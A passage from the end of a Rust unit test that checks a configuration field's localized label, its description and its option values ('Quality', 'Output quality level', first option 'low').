        assert_eq!(field.label.get("en").map(String::as_str), Some("Quality"));
        assert_eq!(field.description.get("en").map(String::as_str), Some("Output quality level"));
        assert_eq!(field.options.len(), 2);
        assert_eq!(field.options[0].value, "low");
    }
}
